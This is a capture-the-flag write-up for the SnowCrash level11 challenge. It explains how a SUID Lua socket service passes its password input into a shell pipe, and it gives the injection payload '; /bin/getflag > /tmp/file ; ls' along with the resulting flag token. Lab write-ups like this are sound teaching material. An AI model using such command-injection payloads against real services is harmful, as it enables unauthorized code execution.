# Abstract

```console
level11@SnowCrash:~$ nc 127.0.0.1 5151
Password: ; /bin/getflag > /tmp/file ; ls
Erf nope..
level11@SnowCrash:~$ cat /tmp/file
Check flag.Here is your token : fa6v5ateaw21peobuub8ipe6s
```

***

# Steps

## Initial indications

```console
level11@SnowCrash:~$ ls -l
total 4
-rwsr-sr-x 1 flag11 level11 668 Mar  5  2016 level11.lua
```
In the homedirectory we find a [lua script](https://github.com/hennneh/snow-crash/wiki/Commands-and-Tools#phpperllua-scripting), which has the SUID bit set with _flag11_.

## Script analysis

```shell
#!/usr/bin/env lua
local socket = require("socket")
local server = assert(socket.bind("127.0.0.1", 5151))
```

The script binds a socket at `localhost` on `port 5151` and then waits to accept a client. As soon as one connects, it'll promt the client to send a password. This password will then be hashed with `sha1sum`. The hash will be compared to `"f05d1d066fb246efe0c6f7d095f909a7a0cf34a0"` and then the server will either respond with "Erf nope.." or "Gz you dumb*".

## Injection

We can inject the `popen` call and run `getflag` as _flag11_ from there. First we must escape the `echo`, then run our `getflag` and redirect the output to a file, as we don't know to which TTY the output would be directed. Finally we need to end our call and redirect some output to the `sha1sum` pipe. 

```shell
; /bin/getflag > /tmp/file ; ls
```
Now we only need to check `/tmp/file` with `cat` and can switch to _level12_.

***

# Sources

[1] [https://www.tutorialspoint.com/lua/lua_operators.htm](https://www.tutorialspoint.com/lua/lua_operators.htm)

[2] [https://stackoverflow.com/questions/10386672/reading-whole-files-in-lua](https://stackoverflow.com/questions/10386672/reading-whole-files-in-lua)

[3] [https://sha1.gromweb.com/?string=NotSoEasy](https://sha1.gromweb.com/?string=NotSoEasy)

[4] [http://www.sha1-online.com/](http://www.sha1-online.com/)

[5] [https://www.lua.org/pil/4.1.html](https://www.lua.org/pil/4.1.html)

***

# Appendix

